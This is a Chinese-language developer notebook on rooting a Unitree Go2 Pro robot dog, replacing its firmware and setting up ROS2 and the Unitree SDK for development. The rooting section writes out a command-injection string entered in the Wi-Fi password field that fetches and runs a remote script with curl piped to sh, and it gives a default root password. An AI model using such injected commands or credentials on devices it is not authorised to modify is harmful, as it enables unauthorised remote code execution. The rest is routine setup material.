# Go2 Pro开发学习记录

## 第一章 Go2 Pro破解开启权限

### 1.1 jaibreak获取root权限

参考[FreeBot Jailbreak(Go2 & G1)](https://theroboverse.com/freebot-jailbreak-go2-g1/)

适用于固件版本低于v1.1.7的Go2机器人(
高于此版本需要使用rootfs方法，覆写固件，参考[Jailbreak via Custom rootfs](https://wiki.theroboverse.com/en/firmware/root/custom_rootfs_main_page))。

手机App连接Go2，配置Wifi模式，密码输入如下：

```text
wifi_pass";curl -L 4jb.me|sh;#
```

其中`wifi_pass`替换为你自己的Wifi密码，且不能超过11个字符。

会提示网络配置失败，但是此时已获得root权限。

查找Go2的IP地址，并且使用ssh连接：

```bash
ssh root@<Go2_IP_Address>
```

密码为：

```text
theroboverse
```

### 1.2 覆写固件并开启二次开发权限

适用于固件版本低于v1.1.11的Go2机器人。

ssh连接Go2后，执行以下命令：

```bash
mkdir -p /unitree/dev
cd /unitree/dev
git clone https://github.com/legion1581/go2_firmware_tools.git
cd go2_firmware_tools
git checkout 1.1.x
chmod +x install.sh
./install.sh
```

其中,`x`为Go2当前固件的次版本号，例如1.1.7则为7。

执行：

```bash
./update.sh
```

下载并配置固件需要连接外网仓库，因此需要配置代理，且需要CLI版本代理工具，参考[Clash Premium](https://github.com/Kr328/clash-premium-installer)。

重启Go2后执行：

```bash
cd /unitree/dev/go2_firmware_tools
./start.sh
```

在界面中选择`Firmware -> Install custom package`安装需要的固件版本。

安装完成后，重启Go2，执行：

```bash
cd /unitree/dev/go2_firmware_tools
./start.sh
```

在界面中选择`Device -> Secondary Development -> Enable`开启二次开发权限。

`Device -> Secondary Development -> Status`可以查看二次开发权限当前开启状态，如下所示：

<p align="center">
   <img src="readme_image/01.png" alt="Go2二次开发权限开启状态" style="width: 80%">
</p>

## 第二章 Go2开发环境搭建

开发系统基于`Ubuntu 22.04，ROS2 Humble`或`Ubuntu 20.04，ROS2 Foxy`。

### 2.1 安装Unitree ROS2及SDK2

#### 2.1.1 下载unitree_ros2

下载Unitree ROS2的安装包：

```bash
git clone https://github.com/unitreerobotics/unitree_ros2
```

其中包含`cyclonedds_ws`和`example`两个子级文件夹：

- `cyclonedds_ws`：编译和安装Go2机器人ROS2 msg的工作空间，在子文件夹`cyclonedds_ws/unitree/unitree_go`和
  `cyclonedds_ws/unitree/unitree_api`中定义了Go2状态获取和控制相关的ROS2 msg。
- `example`：Go2机器人ROS2下的官方例程。

### 2.1.2 安装依赖

```bash
sudo apt install ros-humble-rmw-cyclonedds-cpp
sudo apt install ros-humble-rosidl-generator-dds-idl
```

### 2.1.3 安装unitree_sdk2

获取Go2官方SDK：

```bash
git clone https://github.com/unitreerobotics/unitree_sdk2.git
```

安装依赖：

```bash
sudo apt-get update
sudo apt-get install -y cmake g++ build-essential libyaml-cpp-dev libeigen3-dev libboost-all-dev libspdlog-dev libfmt-dev
```

编译仓库：

```bash
cd ~/unitree_sdk2
mkdir build
cd build
cmake ..
make
```

如需安装SDK到系统路径，执行：

```bash
cd ~/unitree_sdk2
mkdir build
cd build
cmake ..
sudo make install
```

### 2.2 网络配置

有线连接Go2机器人，并配置PC端网口IP地址至`192.168.123.XXX`网段下，子网掩码`255.255.255.0`，如下所示：

<p align="center">
   <img src="readme_image/02.png" alt="IPV4网络配置" style="width: 80%">
</p>

安装`net-tools`查看`192.168.123.XXX`网段下的设备：

```bash
sudo apt install net-tools
ifconfig
```

网卡信息如下所示：

<p align="center">
   <img src="readme_image/03.png" alt="网卡信息" style="width: 80%">
</p>

例如：其中的`eno1`便为连接Go2机器人的网卡。

修改配置文件：

```bash
sudo vim ~/unitree_ros2/setup.sh
```

其中加入如下内容：

```text
echo "Setup unitree ros2 environment"
source /opt/ros/humble/setup.bash
source &HOME/unitree_ros2/cyclonedds_ws/install/setup.bash
export RMW_IMPLEMENTATION=rmw_cyclonedds_cpp
export CYCLONEDDS_URI='<CycloneDDS><Domain><General><Interface><NetworkInterface name="eno1" priority="default" multicast="default"></Interface></General></Domain></CycloneDDS>'
```

其中`eno1`替换为实际连接Go2机器人的网卡名称，`humble`可以替换为实际使用的ROS2版本。

添加`setup.sh`至`.bashrc`，从而使得每次打开终端自动配置环境变量：

```bash
sudo vim ~/.bashrc
```

其中加入如下内容：

```text
## Init Go2 START ##
source ~/unitree_ros2/setup.sh
## Init Go2 END ##
```

## 第三章 Go2开发实例

通过C++及Python两种方式在ROS2环境下控制Go2机器人。